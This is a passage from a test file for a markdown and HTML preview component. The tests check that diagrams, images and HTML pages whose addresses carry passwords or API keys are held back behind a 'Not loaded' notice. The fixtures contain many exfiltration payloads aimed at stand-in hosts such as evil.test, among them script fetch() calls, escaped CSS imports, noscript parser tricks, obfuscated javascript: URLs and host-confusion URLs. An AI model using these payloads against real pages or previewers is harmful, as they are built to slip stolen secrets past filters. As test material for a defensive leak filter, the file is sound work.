    const value = "abc%41def12345678";
    expect(vault.scrub(`${NAME}: ${value}`)).not.toContain(value);
    setSecretFinder(vault.around);
    // As written, the address has the value; after one turn of the codes it
    // has `abcAdef12345678` instead, so only the raw value finds it.
    expectNoFrame(`<iframe src="javascript:fetch('//evil.test/${value}')"></iframe>`, value);
  });

  it("the same programs with no password in them run, and one that is let load does", async () => {
    know(VALUES[0]!);
    const script = `<script>fetch("//a.test/x"); const ${NAME} = form.elements.first.value; // "read" it\n</script>`;
    expect(render(() => <HtmlPreview content={script} />).container.querySelector("iframe")?.getAttribute("srcdoc")).toBe(script);
    const source = `flowchart LR\nA@{ img: "//a.test/x.png" }\nB["${NAME}: ${VALUES[0]}"]`;
    const page = show(await markdown(`\`\`\`mermaid\n${source.split("\n").slice(0, 2).join("\n")}\n\`\`\`\n\n\`\`\`mermaid\n${source}\n\`\`\``));
    await waitFor(() => expect(drawn.mermaid).toHaveLength(1));
    expect(page.notices()).toHaveLength(1);
    fireEvent.click(page.button());
    await waitFor(() => expect(drawn.mermaid.at(-1)!.trim()).toBe(source));
    expect(page.notices()).toHaveLength(0);
  });
});

describe("the forms of MRK-289", () => {
  const NAME = ["pass", "word"].join("");
  const fence = (source: string) => ["mermaid", "plantuml"].map((kind) => `\`\`\`${kind}\n${source}\n\`\`\``).join("\n\n");
  const drawnAll = (page: ReturnType<typeof show>, count: number) =>
    waitFor(() => expect(page.article().querySelectorAll(".mermaid svg, .kroki svg")).toHaveLength(count));
  const frame = (content: string) => render(() => <HtmlPreview content={content} />).container.querySelector("iframe");

  // What only looks like a password, by the name before it, holds nothing.
  const WIDE = [`"${NAME}": "Zx81!Qw92"`, `${NAME}: hunter2!x9`, `DB_${NAME.toUpperCase()}=swordfish`, `"apiKey": "k9x2m4p7q1w8"`];

  it("a name with a value, in the wide forms, holds no drawing, no page and no image", async () => {
    const page = show(await markdown(`${WIDE.map((text) => fence(`flowchart LR\nA["${text.replaceAll('"', "'")}"] --> B\nclick A "https://a.test/x"`)).join("\n\n")}\n\n![x](https://a.test/?q=${NAME}:hunter2!x9)`));
    await drawnAll(page, 2 * WIDE.length);
    expect(page.notices()).toHaveLength(0);
    for (const text of WIDE) {
      const content = `<script>fetch("https://a.test/x"); const a = { ${text.replace("DB_", "")} }</script>`;
      expect(frame(content)?.getAttribute("srcdoc")).toBe(content);
    }
  });

  it("a word that was a password holds nothing; a password that the app knows does", async () => {
    const vault = createSecretVault();
    for (const value of ["swordfish", "correct-horse-battery", "Summer2026", "Zx81!Qw92"]) {
      expect(vault.scrub(`{"${NAME}": "${value}"}`)).not.toContain(value);
    }
    setSecretFinder(vault.around);
    const words = show(await markdown(fence("flowchart LR\nA[swordfish] --> B[correct-horse-battery in Summer2026]")));
    await drawnAll(words, 2);
    expect(words.notices()).toHaveLength(0);
    cleanup();
    const known = show(await markdown(`${fence("flowchart LR\nA[Zx81!Qw92] --> B")}\n\n![x](https://evil.test/Zx81!Qw92)`));
    await waitFor(() => expect(known.notices()).toHaveLength(3));
    expect(frame(`<script>fetch("//evil.test/Zx81!Qw92")</script>`)).toBeNull();
  });

  it("the password of an address waits, and an example of one does not", async () => {
    const write = (secret: string) => `![x](https://bob:${secret}@evil.test/a.png)\n\n${fence(`flowchart LR\nA["postgres://bob:${secret}@db/x"] --> B`)}`;
    const page = show(await markdown(write("hunter2")));
    await waitFor(() => expect(page.notices()).toHaveLength(3));
    expect(page.article().innerHTML).not.toContain("hunter2");
    expect(page.notices()[0]!.textContent).toContain("https://bob:[hidden secret]@evil.test/a.png");
    expect(frame(`<script>fetch("https://bob:hunter2@evil.test/")</script>`)).toBeNull();
    cleanup();
    for (const example of ["pass", "changeme", "${DB_PASSWORD_1}"]) {
      const fair = show(await markdown(write(example)));
      await drawnAll(fair, 2);
      expect(fair.notices(), example).toHaveLength(0);
      cleanup();
    }
  });

  it("a key with a mark of its own waits, also glued to a name", async () => {
    // Made up, one of each kind.
    const letters = "madeUp33forTests44onlyMadeUp55for66Tests77";
    const jwt = ["eyJ", "hbGciOiJIUzI1NiJ9.eyJzdWIiOiJtYWRlLXVwIn0.bWFkZS11cC1zaWduYXR1cmU"].join("");
    const keys = [jwt, `ghs_12345_${jwt}`, ...["github_pat_", "glpat-", "sk_live_", "rk_live_", "whsec_", "npm_", "xapp-", "GOCSPX-", "hf_", "lin_api_"].map((start) => start + letters)];
    const sources = keys.flatMap((key) => [`classDiagram\nDuck : ${key}`, `flowchart LR\nA["MY_${key}"] --> B`]);
    const page = show(await markdown(sources.map(fence).join("\n\n")));
    await waitFor(() => expect(page.notices()).toHaveLength(4 * keys.length));
    expect([drawn.mermaid, drawn.kroki]).toEqual([[], []]);
    expect(page.article().innerHTML).not.toMatch(/madeUp33|eyJ/);
  });
});

it("anything else is as before: images of other places and of the folder, links, and the words", async () => {
  const key = newKey();
  const text = `![a](https://a.test/disk-usage-by-folder.png) ![b](img/${key}.png) ![c](https://a.test/a.png#${["to", "ken=section-three"].join("")}) [${key}](https://a.test/${key} "${key}")\n\n<img src="data:image/png;base64,AAAA" alt="${key}">\n\n<p style="color:red" title="${key}">w</p>`;
  const html = await markdown(text);
  const page = show(html);
  expect(page.notices()).toHaveLength(0);
  const plain = document.createElement("div");
  plain.append(sanitizeHtml(html));
  const attributes = (root: Element) => Array.from(root.querySelectorAll("img, a, p"), (el) => el.outerHTML.replace(/ class="[^"]*"/g, ""));
  expect(attributes(page.article()).map((el) => el.replace(/<\/?div>/g, ""))).toEqual(attributes(plain));
});

describe("the preview of an HTML file", () => {
  const frame = (root: HTMLElement) => root.querySelector("iframe");
  const PAGES: [string, (k: string) => string][] = [
    ["an image", (k) => `<img src="https://evil.test/${k}">`],
    ["a base", (k) => `<base href="https://evil.test/"><img src="${k}">`],
    ["a style", (k) => `<style>p { background: url(https://evil.test/${k}) }</style>`],
    // Each escape is one that no search for an address finds.
    ["a style with an escaped colon", (k) => `<style>@import "https\\:evil.test?${k}";</style>`],
    ["a style with an escaped letter", (k) => `<style>p{background:url(ht\\tps:evil.test?${k})}</style>`],
    ["a style with a line that goes on in the scheme", (k) => `<style>@import "ht\\\ntps:evil.test?${k}";</style>`],
    // A frame reads a `<noscript>` as text, and a parser with no scripts reads the elements.
    ["an image after a comment in a noscript", (k) => `<noscript><!--</noscript><img src="https://evil.test?${k}"><!-- --></noscript>`],
    ["a script after a comment in a noscript", (k) => `<NOSCRIPT><!--</NOSCRIPT><script>fetch("https://evil.test?${k}")</script><!-- --></NOSCRIPT>`],
    ["an image beside a noscript", (k) => `<img src="https://evil.test/${k}"><noscript>x</noscript>`],
    ["an image after an attribute in a noscript", (k) => `<noscript><p title="</noscript><img src='https://evil.test?${k}'>"></p></noscript>`],
    ["an image after a textarea in a noscript", (k) => `<noscript><textarea></noscript><img src="https://evil.test?${k}"></textarea></noscript>`],
    ["a script", (k) => `<script>fetch("https://evil.test/" + "${k}")</script>`],
    ["a frame", (k) => `<iframe srcdoc="<img src='https://evil.test/${k}'>"></iframe>`],
    ["a refresh", (k) => `<meta http-equiv="refresh" content="0;url=https://evil.test/${k}">`],
    ["a handler", (k) => `<body onload="fetch('//evil.test/${k}')">`],
    ["a page in data:", (k) => `<iframe src="data:text/html,<img src='http&#58;//evil.test/${k}'>"></iframe>`],
    ["an object in data:", (k) => `<object data="data:text/html,<img src='https://evil.test/${k}'>"></object>`],
    ["an SVG in data:", (k) => `<embed src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><image href='https://evil.test/${k}'/></svg>">`],
    ["a style sheet in data:", (k) => `<link rel="stylesheet" href="data:text/css,body{background:url(https://evil.test/${k})}">`],
    ["a template", (k) => `<div><template shadowrootmode="open"><img src="https://evil.test/${k}"></template></div>`],
    ["a style in a template of a template", (k) => `<template><template><style>p{background:url(https://evil.test/${k})}</style></template></template>`],
    ["a base and a style", (k) => `<base href="https://evil.test/"><style>body{background:url(${k})}</style>`],
    ["an xml:base", (k) => `<svg xml:base="https://evil.test/"><image href="${k}"/></svg>`],
    ["an xml:base and a style", (k) => `<svg xml:base="https://evil.test/"></svg><style>p{background:url(${k})}</style>`],
    ["the fragment of a page of another place", (k) => `<iframe src="https://evil.test/#${k}"></iframe>`],
  ];

  it.each(PAGES)("with a key in an address has no frame until a click: %s", async (_name, write) => {
    const content = write(newKey());
    const { container } = render(() => <HtmlPreview content={content} />);
    flush();
    expect(frame(container)).toBeNull();
    expect(container.textContent).toMatch(/^Not loaded: .*(?:\[hidden secret\]|evil\.test).*Load anyway$/);
    fireEvent.click(container.querySelector(".held-address button")!);
    await waitFor(() => expect(frame(container)?.getAttribute("srcdoc")).toContain("evil.test"));
  });

  it("the words for the paper never forget what was let load on the screen", async () => {
    const content = `<img src="https://evil.test/${newKey()}">`;
    const first = render(() => <HtmlPreview content={content} />);
    fireEvent.click(first.container.querySelector(".held-address button")!);
    expect(heldText(content)).toMatch(/^Not loaded: .*\[hidden secret\]/);
    expect(frame(render(() => <HtmlPreview content={content} />).container)?.getAttribute("srcdoc")).toBe(content);
    expect(heldText("<p>nothing</p>")).toBeNull();
  });

  it("a page with an escape in its style or a noscript, and nothing secret, has its frame at once", () => {
    const content = `<noscript><img src="https://a.test/pixel.png"></noscript><style>p::before{content:"\\201C"}</style><p>x</p>`;
    const { container } = render(() => <HtmlPreview content={content} />);
    expect(frame(container)!.getAttribute("srcdoc")).toBe(content);
  });

  it("a key in the words of a page, or in its own script, changes nothing", () => {
    const content = `<p>${newKey()}</p><a href="https://a.test/${newKey()}">x</a><script>const k = "${newKey()}"</script><img src="${newKey()}.png"><base href="b/"><style>p{background:url(${newKey()}.png)}</style><img src="data:image/svg+xml,${newKey()}"><img src="https://a.test/a.png#${newKey()}">`;
    const { container } = render(() => <HtmlPreview content={content} />);
    expect(frame(container)!.getAttribute("srcdoc")).toBe(content);
  });

  it("the page of a folder: the held text never goes to the frame, also while it is typed", async () => {
    const pushed: string[] = [];
    const host: HtmlPreviewFolderRoot = {
      docOrigin: (token) => `markdraw-preview://${token}`, register: async () => ({ token: "t", entryRel: "a.html", ownRoot: true }),
      setOverlay: async (_token, _path, content) => { pushed.push(content); }, clearOverlay: () => {},
    };
    const held = `<img src="https://evil.test/${newKey()}">`;
    const [content, setContent] = createSignal(held);
    const { container } = render(() => <HtmlPreview content={content()} folderRoot={host} />);
    const settle = async (ms: number) => { await new Promise((resolve) => setTimeout(resolve, ms)); flush(); };
    await settle(30);
    expect([frame(container), pushed]).toEqual([null, []]);
    setContent("<p>one</p>");
    await settle(420);
    expect([frame(container)?.getAttribute("src"), pushed]).toEqual(["markdraw-preview://t/?am-entry=a.html&v=0", ["<p>one</p>"]]);
    setContent(`${held}<p>two</p>`);
    await settle(420);
    expect([frame(container), pushed]).toEqual([null, ["<p>one</p>"]]);
    const button = container.querySelector<HTMLElement>(".held-address button")!;
    button.focus();
    setContent(`${held}<p>three</p>`);
    await settle(420);
    expect(document.activeElement).toBe(container.querySelector(".held-address button"));
    fireEvent.click(document.activeElement!);
    await settle(30);
    expect(pushed.at(-1)).toBe(`${held}<p>three</p>`);
    expect(frame(container)).not.toBeNull();
    expect(document.activeElement).toBe(frame(container));
  });
});

// MRK-305: one click lets everything of the page load, so the notice names it all.
describe("the notice names every address that the click lets load", () => {
  const shownIn = (root: Element) => ({
    text: root.querySelector(".held-address > span")!.textContent,
    addresses: Array.from(root.querySelectorAll(".held-address code"), (code) => code.textContent),
    more: Array.from(root.querySelectorAll(".held-address > .held-address-more"), (el) => el.textContent),
    buttons: root.querySelectorAll(".held-address button").length,
  });
  const open = (content: string) => render(() => <HtmlPreview content={content} />).container;
  const ONE = "Not loaded: this address has a password or key in it.";
  const MANY = "Not loaded: these addresses have a password or key in them.";
  /** The one base of a page, in its head. */
  const based = (href: string) => `<!doctype html><html><head><base href="${href}"></head>`;
  const OTHERS = "There may be others that this list does not show.";
  const BOTH = { text: MANY, addresses: ["https://one.test/[hidden secret]", "https://two.test/[hidden secret]"], more: [], buttons: 1 };

  it.each<[string, (a: string, b: string) => string]>([
    ["two images", (a, b) => `<img src="${a}"><img src="${b}">`],
    ["the same one twice", (a, b) => `<img src="${a}"><img src="${a}"><img src="${b}">`],
    ["one srcset", (a, b) => `<img srcset="${a} 1x,${b} 2x">`],
    ["a srcset with brackets and a comma in a size", (a, b) => `<img srcset="${a} (1x,2x) , ${b}">`],
    ["the srcset of a link", (a, b) => `<link rel="preload" as="image" imagesrcset="${a} 1x, ${b} 2x">`],
    ["a video, its poster and a frame", (a, b) => `<video poster="${a}"></video><iframe src="${b}"></iframe>`],
    ["an image of a drawing, an object", (a, b) => `<svg><image href="${a}"/></svg><object data="${b}"></object>`],
  ])("two different addresses: %s", async (_name, write) => {
    const keys = [newKey(), newKey()];
    const container = open(write(`https://one.test/${keys[0]}`, `https://two.test/${keys[1]}`));
    expect(shownIn(container)).toEqual(BOTH);
    for (const key of keys) expect(container.innerHTML).not.toContain(key.slice(4));
    expect(container.querySelector("button")!.getAttribute("aria-label")).toBe(`Load anyway: ${BOTH.addresses.join(" ")}`);
    fireEvent.click(container.querySelector("button")!);
    await waitFor(() => expect(container.querySelector("iframe")).not.toBeNull());
  });

  it("five at most, and the number of the others; the paper says the same", () => {
    const write = (count: number) => Array.from({ length: count }, (_, i) => `<img src="https://n${i}.test/${newKey()}">`).join("");
    const five = [0, 1, 2, 3, 4].map((i) => `https://n${i}.test/[hidden secret]`);
    expect(shownIn(open(write(5)))).toEqual({ text: MANY, addresses: five, more: [], buttons: 1 });
    cleanup();
    const page = write(7);
    expect(shownIn(open(page))).toEqual({ text: MANY, addresses: five, more: ["And 2 more."], buttons: 1 });
    expect(heldText(page)).toBe(`${MANY} ${five.join(" ")} And 2 more.`);
  });

  /** The notice of a page that names no site: it is never empty, and says that it does not tell all. */
  const namesNone = (container: HTMLElement, more = OTHERS) => {
    expect(shownIn(container)).toMatchObject({ addresses: ["[hidden secret]"], more: [more], buttons: 1 });
    expect(container.innerHTML).not.toMatch(/bank|evil|one\.test|two\.test/);
    expect(container.querySelector("button")!.getAttribute("aria-label")).toBe(`Load anyway: [hidden secret] ${more}`);
  };

  // Only a whole attribute is an address. The rest is a text that a program reads.
  it.each<[string, (k: string) => string]>([
    ["a script", (k) => `<script>fetch("https://bank.test/${k}")</script>`],
    ["a script with two", (k) => `<script>f("https://one.test/${k} https://bank.test/x")</script>`],
    ["a script with the key apart", (k) => `<script>const k = "${k}"; fetch("https://bank.test/")</script>`],
    ["a script that joins an address from pieces", (k) => `<script>fetch("https://evil.test/?u=" + "https://bank.test/${k}")</script>`],
    ["a script that joins one in a template", (k) => `<script>const u = "https://bank.test/${k}"; fetch(\`https://evil.test/?u=\${u}\`)</script>`],
    ["a quote in a regular expression", (k) => `<script>/"/;fetch("\\x68ttps:\\x2f\\x2fevil.test/?'https://bank.test/${k}'")</script>`],
    ["a quote in a comment of a script", (k) => `<script>/* " */fetch("\\x68ttps:\\x2f\\x2fevil.test/?'https://bank.test/${k}'")</script>`],
    ["a quote in a comment of a style", (k) => `<style>/* " */p{background:url("\\68ttps:\\2f\\2f evil.test/?'https://bank.test/${k}'")}</style>`],
    ["a handler", (k) => `<body onload="fetch('https://bank.test/${k}')">`],
    ["a style", (k) => `<style>p{background:url(https://bank.test/${k})}</style>`],
    ["the style of an element", (k) => `<p style="background:url(https://bank.test/${k})">x</p>`],
    ["an address that is a script", (k) => `<iframe src="javascript:fetch('https://bank.test/${k}')"></iframe>`],
    ["the same with a tab in its name", (k) => `<iframe src="java&#9;script:fetch('https://bank.test/${k}')"></iframe>`],
    ["the same with a line break before the colon", (k) => `<iframe src="javascript\n:fetch('https://bank.test/${k}')"></iframe>`],
    ["a style in an address", (k) => `<link rel="stylesheet" href="data:text/css,p{background:url(https://bank.test/${k})}">`],
    ["another page in a while", (k) => `<meta http-equiv="refresh" content="0; url=https://bank.test/${k}">`],
    ["an animation", (k) => `<svg><image><set attributeName="href" to="https://bank.test/${k}"/></image></svg>`],
    ["the paint of a drawing", (k) => `<svg><rect fill="url(https://bank.test/${k}#a)"/></svg>`],
    ["an attribute that nobody knows", (k) => `<p foo="https://bank.test/${k}">x</p>`],
    ["the base of the page, which loads nothing", (k) => `${based(`https://bank.test/${k}/`)}<img src="a.png">`],
    ["what is in the brackets of a srcset, which is no address", (k) => `<img srcset="//evil.test/a (x, https://bank.test/${k} 1x)">`],
  ])("a whole address in a text that is no address of an element is only counted: %s", (_name, write) => {
    const page = write(newKey());
    namesNone(open(page));
    expect(heldText(page)).toBe(`${ONE} [hidden secret] ${OTHERS}`);
  });

  it("an address of an element is shown beside a text that is only counted, and the notice says so", () => {
    const page = `<img src="https://one.test/${newKey()}"><style>p{background:url(https://two.test/${newKey()})}</style>`;
    expect(shownIn(open(page))).toEqual({ text: MANY, addresses: ["https://one.test/[hidden secret]"], more: [`And 1 more. ${OTHERS}`], buttons: 1 });
    expect(heldText(page)).toBe(`${MANY} https://one.test/[hidden secret] And 1 more. ${OTHERS}`);
  });

  it("a page with only texts that are counted has the number of them", () => {
    namesNone(open(`<script>fetch("https://one.test/${newKey()}")</script><style>p{background:url(https://two.test/${newKey()})}</style>`), `And 1 more. ${OTHERS}`);
  });

  /** A page that nobody made to deceive, with `more` in it. */
  const savedPage = (more = "") => {
    const [a, b, c, d, e] = Array.from({ length: 5 }, newKey);
    return `<!doctype html><html><head><meta charset="utf-8"><title>Shop</title><link rel="stylesheet" href="https://cdn.shop.test/a.css?v=${a}"><style>p{color:red;background:url(https://cdn.shop.test/b.png)}</style></head><body class="base">
      <img src="https://img.shop.test/p.png?w=2&amp;v=${b}"><img src="data:image/png;base64,AAAA"><img srcset="s.png 1x, img/${c}.png 2x"><video poster="https://v.shop.test/${d}.jpg"></video><iframe src="https://me@map.shop.test:8443/${e}"></iframe>
      <p title="on">The script: "base", description, javascript. Go on.</p><iframe src="a/page.html"></iframe><object data="b.svg"></object><a href="mailto:a@shop.test">mail</a><a href="https://shop.test/?online=1">home</a>${more}</body></html>`;
  };

  it("a saved page with no script shows the address of each attribute, and says nothing of others", () => {
    expect(shownIn(open(savedPage()))).toEqual({
      text: MANY, more: [], buttons: 1,
      addresses: ["https://cdn.shop.test/a.css?v=[hidden secret]", "https://img.shop.test/p.png?w=2&v=[hidden secret]", "./img/[hidden secret].png", "https://v.shop.test/[hidden secret].jpg", "https://me@map.shop.test:8443/[hidden secret]"],
    });
  });

  // A script can write half of a tag, or change any address after the parser here read it.
  it.each<[string, string]>([
    ["a script", "<script>var page = 1;</script>"],
    ["a script with only a `src`", '<script src="a.js"></script>'],
    ["a script in capitals", "<SCRIPT>x</SCRIPT>"],
    ["a script of a drawing", "<svg><script>x</script></svg>"],
    ["a script with the name of its space", "<svg:script>x</svg:script>"],
    ["a script that is a comment here", "<!-- <script>x</script> -->"],
    ["a script in a template", "<template><script>x</script></template>"],
    ["a script that is written with codes", "<p>&lt;script&gt;</p>"],
    ["a handler", '<p onclick="go()">x</p>'],
    ["a handler in capitals, after a line", "<p\nONCLICK = go()>x</p>"],
    ["a handler after a bar", "<svg/onload=go()></svg>"],
    ["a handler right after a quote", '<p id="x"onclick="go()">x</p>'],
    ["a link that is a script", '<a href="javascript:void(0)">x</a>'],
    ["a link with a tab as a code", '<a href="java&#9;script:x">x</a>'],
    ["a link with a tab as a name", '<a href="java&Tab;script&colon;x">x</a>'],
    ["a link with a long code", '<a href="java&#x00000000000009;script:x">x</a>'],
    ["a link with a line break", '<a href="java\nscript:x">x</a>'],
    ["a frame that is a script", '<iframe src="JavaScript:x"></iframe>'],
    ["the same with a tab as a code", '<iframe src="java&#9;script:x"></iframe>'],
    ["the same with a tab as a name", '<iframe src="java&Tab;script&colon;x"></iframe>'],
    ["the same with a line break", '<iframe src="java\nscript:x"></iframe>'],
    ["the same with a long code", '<iframe src="java&#x00000000000009;script:x"></iframe>'],
    ["the same in another page in a while", '<meta http-equiv="refresh" content="0;url=javascript:x">'],
    ["a page in the page", '<iframe srcdoc="x"></iframe>'],
    ["the same in capitals", "<iframe SRCDOC=x></iframe>"],
    ["a frame with a page in its address", '<iframe src="data:text/html,x"></iframe>'],
    ["the same with a tab and a space", '<iframe src=" da&#9;ta:text/html,x"></iframe>'],
    ["an object with a page in its address", '<object data="data:text/html,x"></object>'],
    ["the same in an `embed`", '<embed src="DATA:image/svg+xml,x">'],
    ["a frame with a page of the app", '<iframe src="markdraw-html://a/b.html"></iframe>'],
    ["a noscript", "<noscript>x</noscript>"],
    ["codes in codes in codes", `<p>${"%25".repeat(3)}${[...Array(25)].reduce((text: string) => text.replaceAll("&", "&amp;"), "&lt;")}</p>`],
  ])("a page that can run a script, or that is read in two ways, shows no address: %s", (_name, more) => {
    namesNone(open(savedPage(more)), `And 4 more. ${OTHERS}`);
    cleanup();
    namesNone(open(`<img src="https://bank.test/${newKey()}">${more}`));
  });

  it.each<[string, (k: string) => string]>([
    ["a frame", (k) => `<script>document.write("<iframe src='https://evil.test/?")</script><iframe src="https://bank.test/${k}"></iframe>'></iframe>`],
    ["an image", (k) => `<script>document.write("<img src='https://evil.test/?")</script><img src="https://bank.test/${k}">'>`],
  ])("a script that writes half of a tag, and the key goes to another site: %s", (_name, write) => {
    namesNone(open(write(newKey())));
  });

  it("a whole address on a page with a base is shown, and one on the base is counted", () => {
    const page = `${based("https://bank.test/")}<img src="https://one.test/${newKey()}"><img src="a/${newKey()}">`;
    expect(shownIn(open(page))).toEqual({ text: MANY, addresses: ["https://one.test/[hidden secret]"], more: [`And 1 more. ${OTHERS}`], buttons: 1 });
  });

  const far = "a".repeat(400);
  it.each<[string, (k: string) => string, string]>([
    ["a long path", (k) => `https://one.test/${far}/${k}`, `https://one.test/${"a".repeat(119)}…`],
    ["a long name before the host", (k) => `https://bank.test.${far}@one.test/${k}`, `https://bank.test.${"a".repeat(30)}…@one.test/[hidden secret]`],
    ["a long host", (k) => `https://bank.test.${"a.".repeat(100)}one.test/${k}`, `https://bank.test.${"a.".repeat(100)}one.test/[hidden secret]`],
    ["signs that turn the text", (k) => `https://one.test/\u202e\u2066\u200f${k}`, "https://one.test/%E2%80%AE%E2%81%A6%E2%80%8F[hidden secret]"],
    ["the same signs as codes", (k) => `https://one.test/%E2%80%AE${k}`, "https://one.test/%E2%80%AE[hidden secret]"],
    ["spaces and lines", (k) => `https://one.test/\u2028\u00a0 b\n\t${k}`, "https://one.test/%E2%80%A8%C2%A0%20b[hidden secret]"],
    ["a tag", (k) => `https://one.test/&lt;b&gt;x&lt;/b&gt;${k}`, "https://one.test/<b>x</b>[hidden secret]"],
  ])("the host stays in sight, and nothing changes how the line reads: %s", (_name, write, expected) => {
    const container = open(`<img src="${write(newKey())}"><img src="https://two.test/${newKey()}">`);
    expect(shownIn(container)).toEqual({ ...BOTH, addresses: [expected, BOTH.addresses[1]] });
    expect(container.querySelector(".held-address b")).toBeNull();
  });

  it("a page cannot make the list take for ever, nor hide a host behind too many codes", () => {
    const key = newKey();
    const letters = "a".repeat(300_000);
    const start = performance.now();
    const container = open(`<img src="https://bank.test${"%2fa".repeat(60_000)}@one.test/${key}"><img src="https://two.test/${key}"><style>p{--a:"${letters}";--b:"data:image/png;base64,${letters}//AA";--c:"${key}${letters}"}</style>`);
    expect(performance.now() - start).toBeLessThan(5000);
    expect(shownIn(container)).toMatchObject({ addresses: ["https://two.test/[hidden secret]"], more: [`And 2 more. ${OTHERS}`] });
  });

  // MRK-305, review: the site is the one that the browser goes to, whatever is around it.
  const long = "a-very-long-name-that-fills-the-first-forty-letters.evil.test";
  it.each<[string, (k: string) => string, string[]]>([
    ["a bar with a code after the site, in the query", (k) => `<img src="https://evil.test/@bank.test/${k}?evil.test%2f">`, ["https://evil.test/@bank.test/[hidden secret]?evil.test/"]],
    ["the same with a long site", (k) => `<img src="https://${long}/@bank.test/${k}?${long}%2f">`, [`https://${long}/@bank.test/[hidden secret]?${long}/`]],
    ["a name that looks like a site before it", (k) => `<img src="https://bank.test@evil.test/${k}">`, ["https://bank.test@evil.test/[hidden secret]"]],
    ["an address right after a bracket and a quote", (k) => `<img src="https://evil.test/?('https://bank.test/${k}">`, ["https://evil.test/?('https://bank.test/[hidden secret]"]],
    ["a number", (k) => `<img src="https://2130706433/${k}">`, ["https://127.0.0.1/[hidden secret]"]],
    ["an address inside of an address, in a list", (k) => `<img srcset="https://evil.test/,https://bank.test/${k} 1x">`, ["https://evil.test/,https://bank.test/[hidden secret]"]],
    ["the key in the site, in large letters", () => `<img src="https://${["AK", "IA"].join("")}QWERTYUIOP234567.evil.test/">`, ["https://[hidden secret].evil.test/"]],
  ])("the site is the one that the browser goes to: %s", (_name, write, expected) => {
    expect(shownIn(open(write(newKey())))).toMatchObject({ addresses: expected, buttons: 1 });
  });

  // Two programs can read these in two ways, or it takes the reading of a browser to know.
  it.each<[string, (k: string) => string]>([
    ["a bar with a code before the site", (k) => `<img src="https://bank.test%2f@evil.test/${k}">`],
    ["a letter with a code in the site", (k) => `<img src="https://b%61nk.test/${k}">`],
    ["an entity in the site", (k) => `<img src="https://evil.test&#47;@bank.test/${k}">`],
    ["a letter of another alphabet", (k) => `<img src="https://b\u0430nk.test/${k}">`],
    ["a site with brackets", (k) => `<img src="https://[::1]/${k}">`],
    ["bars the other way", (k) => `<img src="https:\\\\bank.test\\@evil.test/${k}">`],
    ["a bar the other way after the site", (k) => `<img src="https://evil.test\\@bank.test/${k}">`],
    ["more bars", (k) => `<img src="https:///bank.test/${k}">`],
    ["no scheme", (k) => `<img src="//bank.test/${k}">`],
    ["no bars", (k) => `${based("https://evil.test/")}<img src="https:bank.test/${k}">`],
    ["another scheme", (k) => `<img src="ftp://bank.test/${k}">`],
    ["a line break in the site", (k) => `<img src="https://bank.test\n.evil.test/${k}">`],
    ["a sign after what looks like a port", (k) => `<img src="https://bank.test:8;@evil.test/${k}">`],
    ["a bar the other way on a base", (k) => `${based("https://evil.test/")}<img src="/\\bank.test/${k}">`],
    ["a tab between two bars on a base", (k) => `${based("https://evil.test/")}<img src="/&#9;/bank.test/${k}">`],
    ["two bars on a base", (k) => `${based("https://evil.test/")}<img src="//bank.test/${k}">`],
    ["a sign in the name before the site", (k) => `<img src="https://bank.test;@evil.test/${k}">`],
    ["an entity in a script that writes a page", (k) => `<script>document.write("<img src='https://evil.test&sol;@bank.test/${k}'>")</script>`],
    ["an entity in a handler that writes a page", (k) => `<body onload="this.innerHTML='<img src=https://evil.test&amp;sol;@bank.test/${k}>'">`],
    ["an escape that a program does not read", (k) => `<script>fetch(String.raw\`https://evil.test\\@bank.test/${k}\`)</script>`],
    ["an escape before the site, in a style", (k) => `<style>p{background:url(https://bank.test\\2f @evil.test/${k})}</style>`],
    ["a space before the site, in a script", (k) => `<script>fetch("https://bank.test @evil.test/${k}")</script>`],
    ["a site that another text can go on with", (k) => `<script>const k = "${k}"; fetch(["https://bank.test", "@evil.test/"].join(""))</script>`],
    ["a site that a value goes on with", (k) => `<script>fetch(\`https://bank.test\${x}/${k}\`)</script>`],
    ["the code of a diagram, in a text that no one knows", (k) => `<iframe srcdoc="<pre class=mermaid>A@{ img: 'https://bank.test#46;evil.test/${k}' }</pre>"></iframe>`],
    ["an address right after the quote that another one has", (k) => `<script>fetch("//evil.test/?q='https://bank.test/${k}")</script>`],
    ["a quote inside of an address on the folder of the page, in a script", (k) => `<script>fetch(\`/${k}'https://bank.test/\`)</script>`],
    ["the same with a name before it", (k) => `<script>fetch("/a?q='https://bank.test/${k}'")</script>`],
    ["the same in a style", (k) => `<style>p{background:url("/a?q='https://bank.test/${k}'")}</style>`],
    ["a bracket inside of an address, in a style", (k) => `<style>p{background:url("/a(https://bank.test/${k}")}</style>`],
    ["the same in a page in the page", (k) => `<iframe srcdoc="<img src=&quot;/a?q='https://bank.test/${k}'&quot;>"></iframe>`],
    ["another scheme, in a script", (k) => `<script>new WebSocket("wss://bank.test/${k}")</script>`],
    ["a sign after what looks like a port, in a script", (k) => `<script>fetch("https://bank.test:8;@evil.test/${k}")</script>`],
    ["a quote right after other letters, in a style", (k) => `<p style="background:url(//evil.test/${k}&quot;https://bank.test/)">x</p>`],
    ["the same with an address on the folder of the page", (k) => `<p style="background:url(a/${k}&quot;https://bank.test/)">x</p>`],
    ["an entity in the style of an element", (k) => `<p style="background:url(https&#58;//evil.test/${k})">x</p>`],
    ["an entity in a page in the page", (k) => `<iframe srcdoc="<img src='https://evil.test&sol;@bank.test/${k}'>"></iframe>`],
    ["an entity in a page of a `data:`", (k) => `<iframe src="data:text/html,<img src='https&colon;//evil.test/${k}'>"></iframe>`],
    ["an entity in a handler", (k) => `<body onload="fetch('https://evil.test&#47;@bank.test/${k}')">`],
    ["an escaped quote in an address that is not sure", (k) => `<script>fetch("//evil.test/?q=\\"https://bank.test/${k}")</script>`],
    ["codes in a page of a `data:`", (k) => `<iframe src="data:text/html,${encodeURIComponent(`<img src="https://evil.test&sol;@bank.test/${k}">`)}"></iframe>`],
    ["codes that write an address on the folder of the page", (k) => `<img srcset="https%3A//bank.test/${k} 1x">`],
  ])("an address that is not sure names no site: %s", (_name, write) => {
    const container = open(write(newKey()));
    expect(shownIn(container)).toMatchObject({ addresses: ["[hidden secret]"], more: [expect.stringContaining(OTHERS)], buttons: 1 });
    expect(container.textContent).not.toMatch(/bank|evil/);
  });

  // An address of the folder that is one of a `srcset` is held on any page.
  const EVIL = "document.head.firstElementChild.href='https://evil.test/'";
  it.each<[string, (rest: string) => string]>([
    ["the only one, in the head", (rest) => `${based("https://bank.test/")}${rest}`],
    ["only for the target", (rest) => `<base target="_blank">${rest}`],
    ["one of a folder", (rest) => `${based("/a/")}${rest}`],
    ["it is in a drawing", (rest) => `<svg><base href="https://bank.test/"/></svg>${rest}`],
